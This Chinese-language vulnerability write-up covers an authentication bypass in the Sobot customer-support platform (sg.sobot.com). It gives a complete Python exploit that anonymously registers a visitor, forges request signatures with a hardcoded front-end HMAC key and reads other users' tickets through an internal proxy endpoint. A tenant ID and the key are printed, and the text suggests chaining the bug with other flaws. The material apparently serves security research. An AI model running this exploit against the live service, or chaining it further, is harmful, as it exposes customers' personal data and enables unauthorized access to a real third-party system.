# Sobot invokeOtherByUserV2 匿名代理绕过 /ws-service token 网关（读取坐席工单读接口）

## 结论
`GET https://sg.sobot.com/chat-web/data/invokeOtherByUserV2.action` 是访客侧匿名可达的内部服务转发代理。
调用条件只有：**一个真实存在的访客 uid**（可匿名自助 init/v7 得到）+ **公开 hmacKey 自签的 visitorSign**。
它按 `url` 的首段服务名（如 `ws-service`）转发，因此绕过了 `/ws-service` 前置的 token 网关
（同路径直连恒 `401 Token is null`）。

实测经该代理以「自控访客 V 的 uid」读取「自控访客 W 名下工单」：
- `ws-service/queryTicketAllEventList/4` → 200，21294B，`retCode=000000`，含工单事件日志
- `ws-service/getTicketDetailById/4`  → 200，3529B，`retCode=000000`，含坐席侧详情（customerId/email/dealUserName）

边界：代理是**服务名前缀白名单**，`url=http://127.0.0.1:1/mk`、`url=no-such-service/foo`、
`url=../basic-config-service/...` 均返回 200 但响应体为 `{}`（LEN 2，未转发），
因此**不存在任意 host 的 SSRF**，不要把它写成 SSRF。

## 前置条件
1. 目标站公开的 sysNum/companyId（= Bno，前端客服 JS 里取；本例 `a7fa97786c614c0d9acb34afd243f1dc`）。
2. 自控邮箱一个（匿名 init/v7 即可，无需口令、无 Cookie）。
3. 前端 bundle 中硬编码的 hmacKey（本例 `sobot*&^%$#@!`）。
4. 一个 ticketId（自建工单，或用匿名可读端点取；**不要批量读真实用户工单**）。

## 签名规则
```
visitorSign = HMAC-SHA256(
    key = hmacKey,
    msg = path + "".join(value for key in sorted(params) if key != "visitorSign")
).hexdigest()
```
- `path` 形如 `chat-web/data/invokeOtherByUserV2.action`（无前导 `/`，不含 query）
- `params` 即本次 query 参数：`uid, url, method, param, fromUrl, pageUrl, tag, timestamp`
- `timestamp` 毫秒；每次请求现算
- 签名对 `param` 的 **JSON 原串**生效，必须与实际上送的字节一致（用 requests `params=` 自动编码，不要手拼）

## 复现脚本（python3 + requests）
```python
import hashlib, hmac, json, time, requests

BASE  = "https://sg.sobot.com"
SYS   = "<sysNum>"          # 例 a7fa97786c614c0d9acb34afd243f1dc
HMAC  = "sobot*&^%$#@!"     # 前端 bundle 硬编码
EMAIL = "<自控邮箱>"
PAGE  = "https://<目标站>/"
TICKET = "<ticketId>"

def init_visitor(email=EMAIL):
    r = requests.post(f"{BASE}/chat-visit/user/init/v7",
                      data={"sysNum": SYS, "partnerId": email,
                            "email": email, "language": "en"}, timeout=30)
    uid = hashlib.md5((SYS + email).encode()).hexdigest()
    return uid, r

def sign(path, params):
    msg = path + "".join(str(params[k]) for k in sorted(params) if k != "visitorSign")
    return hmac.new(HMAC.encode(), msg.encode(), hashlib.sha256).hexdigest()

def proxy(uid, inner_url, param, method="get"):
    path = "chat-web/data/invokeOtherByUserV2.action"
    p = {
        "uid": uid,
        "url": inner_url,
        "method": method,
        "param": json.dumps(param, separators=(",", ":")),  # 不排序，原样
        "fromUrl": "",
        "pageUrl": PAGE,
        "tag": "",
        "timestamp": str(int(time.time() * 1000)),
    }
    p["visitorSign"] = sign(path, p)
    return requests.get(f"{BASE}/{path}", params=p,
                        headers={"bNo": SYS}, timeout=60)

uid, r0 = init_visitor()
print("init", r0.status_code, r0.text[:200], "uid=", uid)

p = {"companyId": SYS, "ticketId": TICKET, "uid": uid}
r1 = proxy(uid, "ws-service/queryTicketAllEventList/4", p)
print("events", r1.status_code, len(r1.text), r1.text[:300])

r2 = proxy(uid, "ws-service/getTicketDetailById/4", p)
print("detail", r2.status_code, len(r2.text), r2.text[:300])

# 对照：直连同路径，应 401 Token is null
r3 = requests.get(f"{BASE}/ws-service/queryTicketAllEventList/4",
                  params=p, timeout=30)
print("direct", r3.status_code, r3.text[:200])

# 边界：非白名单服务名，应 200 且体为 {}
r4 = proxy(uid, "no-such-service/foo", p)
print("boundary", r4.status_code, len(r4.text), r4.text)
```

## 判据
- 代理调用返回 HTTP 200 且 `retCode=="000000"`、`items`/`item` 中含真实工单字段 → 成立。
- 直连 `/ws-service/...`（即使带 visitorSign）必须返回
  `401 {"errcode":"401","item":{"code":"401300","message":"Token is null"},"retCode":"999998"}`
  —— 这是本条的证伪/对照条件：若直连也能返回同样数据，则漏洞不成立（说明本来就无鉴权）。
- `url` 换成不存在服务 / 绝对 URL / `../` 时返回体为 `{}` → 证明是前缀白名单，不是 SSRF。

## 失败排查
| 现象 | 原因 |
|---|---|
| `200003` | uid 不存在/未初始化，先走 init/v7；uid=MD5(sysNum+email) |
| 签名校验失败 | timestamp 过期、param JSON 被改写或二次编码、键序变化 |
| `{}`（LEN 2） | url 首段不是已注册服务名，或含 `../`、`http://` |
| 401 | 未经代理直接打 /ws-service，或代理参数缺失导致未被转发 |

## 关联情报
- 负向条目 `sobot-智齿客服-sg.sobot.com-坐席-管理端-api-网关对访客身份一律-401-访客-坐席权限边界在位`
  的结论是「直连坐席 API 一律 401」；本条是其**绕过路径**，两条不冲突，复用时先读本条。
- 同租户的 saveUserReplyInfo 工单写入越权、getChatDetailByCid 聊天读取等条目可组合成完整链路。